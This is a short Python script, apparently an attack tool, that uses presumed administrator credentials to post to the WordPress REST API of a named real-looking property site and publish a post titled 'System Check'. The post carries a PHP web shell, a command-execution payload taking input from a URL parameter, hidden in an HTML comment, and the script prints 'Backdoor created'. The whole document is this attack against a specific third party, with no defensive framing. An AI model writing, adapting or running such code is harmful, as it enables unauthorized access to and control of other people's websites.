import requests
import json

# If we have the admin credentials
auth = ('esanya', 'password')
base = "https://www.tysons.co.ke/properties"

# Create backdoor post
payload = {
    "title": "System Check",
    "content": "<!-- <?php system($_GET['cmd']); ?> -->",
    "status": "publish",
    "categories": [1]
}

response = requests.post(
    f"{base}/wp-json/wp/v2/posts",
    auth=auth,
    json=payload
)
print(f"Backdoor created: {response.json().get('link')}")
